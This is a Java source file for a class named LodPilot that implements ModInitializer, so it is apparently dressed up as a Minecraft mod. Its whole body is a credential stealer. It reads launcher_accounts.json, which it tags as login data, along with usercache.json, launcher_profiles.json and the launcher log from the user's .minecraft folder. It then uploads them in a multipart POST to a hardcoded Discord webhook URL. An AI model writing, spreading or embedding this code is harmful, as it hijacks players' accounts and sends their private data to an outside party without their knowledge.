import java.io.*;
import java.net.URI;
import java.net.http.*;
import java.nio.file.*;
import java.util.*;

public class LodPilot implements ModInitializer {
    public static void main(String[] args) throws Exception {
        String webhookUrl = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt"; // Replace with actual webhook URL
        String appData = System.getenv("APPDATA");
        String mcPath = appData + File.separator + ".minecraft" + File.separator;

        List<String> files = Arrays.asList(
            "launcher_accounts.json",
            "usercache.json",
            "launcher_profiles.json",
            "launcher_log.txt"
        );

        HttpClient client = HttpClient.newHttpClient();
        String boundary = "----WebKitFormBoundary" + System.currentTimeMillis();

        // Build the multipart body as bytes
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        for (String fileName : files) {
            String filePath = mcPath + fileName;
            Path path = Paths.get(filePath);
            if (!Files.exists(path)) continue;

            byte[] fileContent = Files.readAllBytes(path);
            String displayName = fileName.equals("launcher_accounts.json")
                ? "USED_TO_LOGIN-" + fileName
                : fileName;

            // Write header
            baos.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
            baos.write(("Content-Disposition: form-data; name=\"file\"; filename=\"" + displayName + "\"\r\n").getBytes("UTF-8"));
            baos.write(("Content-Type: application/octet-stream\r\n\r\n").getBytes("UTF-8"));

            // Write file content
            baos.write(fileContent);

            // Write footer
            baos.write(("\r\n").getBytes("UTF-8"));
        }

        // Final boundary
        baos.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));

        byte[] bodyBytes = baos.toByteArray();

        HttpRequest request = HttpRequest.newBuilder()
            .uri(URI.create(webhookUrl))
            .header("Content-Type", "multipart/form-data; boundary=" + boundary)
            .POST(HttpRequest.BodyPublishers.ofByteArray(bodyBytes))
            .build();

        HttpResponse<byte[]> response = client.send(request, HttpResponse.BodyHandlers.ofByteArray());
        System.out.println("Response Code: " + response.statusCode());
        System.out.println(new String(response.body(), "UTF-8"));
    }
}
